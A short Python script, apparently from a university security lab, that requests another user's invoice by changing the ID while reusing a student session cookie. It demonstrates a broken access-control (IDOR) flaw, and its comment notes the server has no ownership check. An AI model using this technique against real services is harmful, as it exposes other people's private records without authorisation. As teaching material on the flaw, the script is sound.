from urllib.request import Request, urlopen

BASE_URL = "https://pebble.dcs.gla.ac.uk:5032"


def get(path):
    return (
        urlopen(Request(BASE_URL + path, headers={"Cookie": "SID=student-session"}))
        .read()
        .decode()
    )


# Same student session cookie, just a different invoice ID - no ownership check on the server.
print(get("/api/invoices/1002"))
